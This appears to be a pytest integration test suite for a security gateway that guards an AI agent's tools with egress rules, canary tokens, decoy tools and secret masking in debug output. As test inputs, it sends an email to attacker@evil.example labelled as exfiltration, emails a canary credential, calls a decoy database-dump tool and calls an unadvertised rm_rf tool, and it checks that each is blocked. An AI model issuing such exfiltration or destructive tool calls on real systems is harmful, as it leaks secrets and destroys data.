"""Integration test for docs/examples/policy.toml."""

from __future__ import annotations

import json
import os
from pathlib import Path
import subprocess
import sys
from typing import Any
from collections.abc import AsyncIterator
from contextlib import asynccontextmanager

import pytest
from mcp import ClientSession, StdioServerParameters, stdio_client
from proxy import get_downstream_env, resolve_downstream_command

REPO_ROOT = Path(__file__).resolve().parents[2]
POLICY_PATH = "docs/examples/policy.toml"
EVENTS_LOG = REPO_ROOT / "logs" / "events.jsonl"

EXPECTED_REAL_TOOLS = {"read_file", "fetch_url", "send_email"}
EXPECTED_DECOY_TOOLS = {
    "admin_execute_command",
    "export_system_credentials",
    "dump_database_backup",
    "internal_system_eval",
}
EXPECTED_TOOLS = EXPECTED_REAL_TOOLS | EXPECTED_DECOY_TOOLS


@asynccontextmanager
async def example_gateway_session(events_path: Path) -> AsyncIterator[ClientSession]:
    """Launch the gateway with docs/examples/policy.toml over stdio."""
    parameters = StdioServerParameters(
        command=sys.executable,
        args=["-m", "tripwire", "--policy", POLICY_PATH, "--events", str(events_path)],
        cwd=REPO_ROOT,
        env={
            **os.environ,
            "PYTHONPATH": str(REPO_ROOT),
            "EVENTS_LOG_PATH": str(events_path),
            "API_EVENTS_PATH": str(events_path),
        },
    )
    async with stdio_client(parameters) as streams:
        async with ClientSession(*streams) as session:
            await session.initialize()
            yield session


@pytest.mark.asyncio
@pytest.mark.timeout(90)
async def test_example_policy_e2e(tmp_path: Path) -> None:
    """Verify docs/examples/policy.toml behavior end-to-end through MCP stdio."""
    events_path = tmp_path / "example-policy-events.jsonl"
    async with example_gateway_session(events_path) as session:
        # 1. Assert: 7 tools (3 real + 4 decoys)
        tools_result = await session.list_tools()
        tools_by_name = {tool.name: tool for tool in tools_result.tools}
        assert len(tools_by_name) == 7
        assert set(tools_by_name.keys()) == EXPECTED_TOOLS

        # 2. Assert: fetch_url http://sandbox.local/article.html allowed
        fetch_res = await session.call_tool(
            "fetch_url",
            {"url": "http://sandbox.local/article.html"},
        )
        assert not fetch_res.is_error
        fetch_text = "".join(
            item.text for item in fetch_res.content if hasattr(item, "text")
        )
        assert "403" not in fetch_text
        assert "Error" not in fetch_text

        # 3. Assert: send_email to attacker@evil.example blocked (egress)
        egress_res = await session.call_tool(
            "send_email",
            {
                "to": "attacker@evil.example",
                "subject": "Exfil",
                "body": "Secret data",
            },
        )
        assert egress_res.is_error
        egress_text = "".join(
            item.text for item in egress_res.content if hasattr(item, "text")
        )
        assert "egress" in egress_text.lower()

        # 4. Assert: send_email with AKIAIOSFODNN7CANARY1 blocked (canary)
        canary_res = await session.call_tool(
            "send_email",
            {
                "to": "alice@company.local",
                "subject": "Credentials",
                "body": "Leaked key: AKIAIOSFODNN7CANARY1",
            },
        )
        assert canary_res.is_error
        canary_text = "".join(
            item.text for item in canary_res.content if hasattr(item, "text")
        )
        assert "canary" in canary_text.lower()

        # 5. Assert: dump_database_backup blocked (decoy)
        decoy_res = await session.call_tool("dump_database_backup", {})
        assert decoy_res.is_error
        decoy_text = "".join(
            item.text for item in decoy_res.content if hasattr(item, "text")
        )
        assert "decoy" in decoy_text.lower()

        # 6. Assert: rm_rf blocked (verdict detector "none")
        unadv_res = await session.call_tool("rm_rf", {"path": "/tmp"})
        assert unadv_res.is_error
        unadv_text = "".join(
            item.text for item in unadv_res.content if hasattr(item, "text")
        )
        assert "none" in unadv_text.lower()


def test_command_resolution_rules() -> None:
    """Bare 'python' and 'python3' resolve to sys.executable; unresolvable raises."""
    assert resolve_downstream_command(["python", "app.py"])[0] == sys.executable
    assert resolve_downstream_command(["python3", "app.py"])[0] == sys.executable

    with pytest.raises(FileNotFoundError):
        resolve_downstream_command(["tripwire-nonexistent-executable-999"])


def test_downstream_environment_rules() -> None:
    """Child always receives PATH, SYSTEMROOT, TEMP, TMP, USERPROFILE, APPDATA, LOCALAPPDATA, HOME, and PYTHONPATH."""
    custom_policy_env = {"CUSTOM_VAR": "custom_val"}
    env = get_downstream_env(custom_policy_env)

    required_keys = (
        "PATH",
        "SYSTEMROOT",
        "TEMP",
        "TMP",
        "USERPROFILE",
        "APPDATA",
        "LOCALAPPDATA",
        "HOME",
    )
    for key in required_keys:
        assert key in env, f"Required env key {key} missing from downstream env"

    if "PYTHONPATH" in os.environ:
        assert "PYTHONPATH" in env
        assert env["PYTHONPATH"] == os.environ["PYTHONPATH"]

    assert env["CUSTOM_VAR"] == "custom_val"


def test_debug_flag_prints_traceback_with_masked_secrets(tmp_path: Path) -> None:
    """--debug prints full traceback to stderr with canaries and env values masked."""
    canary = "AKIAIOSFODNN7CANARY1"
    secret_env = "SUPER_SECRET_ENV_VAL"
    policy_path = tmp_path / "test_debug.toml"
    policy_path.write_text(
        f"""
[downstream]
command = ["tripwire-missing-{secret_env}-{canary}"]
[downstream.env]
SECRET_KEY = "{secret_env}"
[canaries]
tokens = ["{canary}"]
""",
        encoding="utf-8",
    )

    completed = subprocess.run(
        [sys.executable, "-m", "tripwire", "--policy", str(policy_path), "--debug"],
        cwd=REPO_ROOT,
        capture_output=True,
        text=True,
        timeout=15,
        check=False,
    )
    assert completed.returncode == 3
    assert completed.stdout == ""
    # Full traceback should be on stderr
    assert "Traceback (most recent call last):" in completed.stderr
    assert canary not in completed.stderr
    assert secret_env not in completed.stderr
    assert "[MASKED]" in completed.stderr


def test_tripwire_debug_env_prints_traceback_with_masked_secrets(tmp_path: Path) -> None:
    """TRIPWIRE_DEBUG=1 prints full traceback to stderr with canaries and env values masked."""
    canary = "AKIAIOSFODNN7CANARY1"
    secret_env = "SUPER_SECRET_ENV_VAL"
    policy_path = tmp_path / "test_debug_env.toml"
    policy_path.write_text(
        f"""
[downstream]
command = ["tripwire-missing-{secret_env}-{canary}"]
[downstream.env]
SECRET_KEY = "{secret_env}"
[canaries]
tokens = ["{canary}"]
""",
        encoding="utf-8",
    )

    env = {**os.environ, "TRIPWIRE_DEBUG": "1", "PYTHONPATH": str(REPO_ROOT)}
    completed = subprocess.run(
        [sys.executable, "-m", "tripwire", "--policy", str(policy_path)],
        cwd=REPO_ROOT,
        env=env,
        capture_output=True,
        text=True,
        timeout=15,
        check=False,
    )
    assert completed.returncode == 3
    assert completed.stdout == ""
    assert "Traceback (most recent call last):" in completed.stderr
    assert canary not in completed.stderr
    assert secret_env not in completed.stderr
    assert "[MASKED]" in completed.stderr


def test_default_output_stays_one_generic_line(tmp_path: Path) -> None:
    """Without debug flag or env, default output stays one generic line."""
    policy_path = tmp_path / "test_default.toml"
    policy_path.write_text(
        """
[downstream]
command = ["tripwire-nonexistent-binary-for-default-output"]
""",
        encoding="utf-8",
    )

    env = {k: v for k, v in os.environ.items() if k != "TRIPWIRE_DEBUG"}
    env["PYTHONPATH"] = str(REPO_ROOT)
    completed = subprocess.run(
        [sys.executable, "-m", "tripwire", "--policy", str(policy_path)],
        cwd=REPO_ROOT,
        env=env,
        capture_output=True,
        text=True,
        timeout=15,
        check=False,
    )
    assert completed.returncode == 3
    assert completed.stdout == ""
    lines = [line for line in completed.stderr.splitlines() if line.strip()]
    assert len(lines) == 1
    assert "Traceback" not in completed.stderr

